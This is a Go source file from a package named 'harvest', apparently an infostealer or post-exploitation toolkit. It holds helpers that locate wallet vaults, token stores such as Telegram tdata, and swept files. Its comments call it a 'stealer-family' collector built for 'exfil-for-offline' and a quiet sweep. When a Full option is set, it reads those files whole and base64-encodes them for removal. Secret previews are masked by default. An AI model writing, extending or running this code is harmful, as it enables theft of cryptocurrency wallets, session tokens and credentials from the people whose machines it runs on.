package harvest

import (
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

// mask returns a safe, redacted preview of a secret value: enough to recognise
// it (prefix like "AKIA", a token scheme) without disclosing the secret.
//
//	""            -> ""
//	"short"       -> "*****"        (<=8 runes: fully masked, length preserved)
//	"AKIA...W4B2" -> "AKIA…W4B2 (40)" (first 4 + last 4 + length)
func mask(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return ""
	}
	r := []rune(s)
	if len(r) <= 8 {
		return strings.Repeat("*", len(r))
	}
	return fmt.Sprintf("%s…%s (%d)", string(r[:4]), string(r[len(r)-4:]), len(r))
}

// maskLine redacts the secret-looking span of a single line while keeping the
// surrounding context, so a history line stays legible but the secret does not
// leak. It masks the value after the last '=' , ':' or space run that follows a
// secret keyword; if no anchor is found it masks the longest token.
func maskLine(line string) string {
	line = strings.TrimRight(line, "\r\n")
	fields := strings.Fields(line)
	if len(fields) == 0 {
		return ""
	}
	// Mask the longest field (usually the secret/token) and any key=value pair
	// whose key looks sensitive.
	longest := 0
	for i, f := range fields {
		if len(f) > len(fields[longest]) {
			longest = i
		}
		if k, v, ok := strings.Cut(f, "="); ok && v != "" && looksSecretName(k) {
			fields[i] = k + "=" + mask(v)
		}
	}
	if len([]rune(fields[longest])) > 8 && !strings.Contains(fields[longest], "…") {
		fields[longest] = mask(fields[longest])
	}
	return strings.Join(fields, " ")
}

// homeDir returns the current user's home directory, or "" if it cannot be
// determined (in which case collectors that depend on it simply find nothing).
func homeDir() string {
	if h, err := os.UserHomeDir(); err == nil && h != "" {
		return h
	}
	return ""
}

// readFileCapped reads up to max bytes of a file. Credential files are small;
// the cap guards against accidentally slurping a huge file into a finding.
func readFileCapped(path string, max int64) ([]byte, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		return nil, err
	}
	if fi.IsDir() {
		return nil, fmt.Errorf("is a directory")
	}
	n := fi.Size()
	if n > max {
		n = max
	}
	buf := make([]byte, n)
	_, err = f.Read(buf)
	return buf, err
}

// fileExists reports whether path exists and is a regular file.
func fileExists(path string) bool {
	fi, err := os.Stat(path)
	return err == nil && fi.Mode().IsRegular()
}

// dirExists reports whether path exists and is a directory.
func dirExists(path string) bool {
	fi, err := os.Stat(path)
	return err == nil && fi.IsDir()
}

// maxArtifactBytes caps the raw bytes exfiltrated per located artifact when Full
// is set. Wallet vaults, token stores and swept files are small; a larger file
// is reported by path only (fetch it explicitly with `download`).
const maxArtifactBytes = 25 * 1024 * 1024

// artifactFinding builds a located-store finding for the loud stealer-family
// collectors (wallets/tokens/filesweep): a redacted "N bytes" preview always,
// and the raw bytes (base64) only when Full is set and the file is within the
// size cap. It NEVER decrypts — it is the shared locate + exfil-for-offline
// primitive, mirroring collectBrowser's browserFinding.
func artifactFinding(col, typ, path, detail string, encrypted bool, opt Options) Finding {
	fi, _ := os.Stat(path)
	var size int64
	if fi != nil {
		size = fi.Size()
	}
	f := Finding{
		Collector: col,
		Type:      typ,
		Path:      path,
		Encrypted: encrypted,
		Preview:   humanSize(size),
		Detail:    detail,
	}
	if opt.Full {
		if size > maxArtifactBytes {
			f.Detail = detail + fmt.Sprintf(" (too large to exfil: %d bytes; fetch via download)", size)
		} else if data, err := os.ReadFile(path); err == nil {
			f.Value = "base64:" + base64.StdEncoding.EncodeToString(data)
		}
	}
	return f
}

// dirArtifacts locates the load-bearing files inside a wallet/token vault
// DIRECTORY (LevelDB stores, Telegram tdata, …) and returns one finding per
// regular file, walking at most a shallow depth so a huge cache tree does not
// blow up the result. The directory itself is not zipped here — burst bundling
// (opt.Bundle) folds the individual findings into a single archive afterwards.
func dirArtifacts(col, typ, dir, detail string, opt Options) []Finding {
	var out []Finding
	const maxFiles = 64
	root := filepath.Clean(dir)
	_ = filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if err != nil || len(out) >= maxFiles {
			return nil
		}
		if d.IsDir() {
			// Limit recursion depth to keep the sweep cheap and quiet.
			if depthUnder(root, p) > 2 {
				return filepath.SkipDir
			}
			return nil
		}
		if d.Type().IsRegular() {
			out = append(out, artifactFinding(col, typ, p, detail, true, opt))
		}
		return nil
	})
	return out
}

// depthUnder reports how many path separators deep `p` is beneath `root`.
func depthUnder(root, p string) int {
	rel, err := filepath.Rel(root, p)
	if err != nil {
		return 0
	}
	if rel == "." {
		return 0
	}
	return strings.Count(rel, string(filepath.Separator)) + 1
}

// humanSize renders a byte count as a short redacted preview.
func humanSize(n int64) string {
	switch {
	case n >= 1<<20:
		return fmt.Sprintf("encrypted store, %.1f MiB", float64(n)/(1<<20))
	case n >= 1<<10:
		return fmt.Sprintf("encrypted store, %.1f KiB", float64(n)/(1<<10))
	default:
		return fmt.Sprintf("encrypted store, %d bytes", n)
	}
}

// join is filepath.Join with an empty-base guard so a missing home dir yields an
// empty path (which fileExists reports as absent) rather than a bogus relative one.
func join(base string, elem ...string) string {
	if base == "" {
		return ""
	}
	return filepath.Join(append([]string{base}, elem...)...)
}
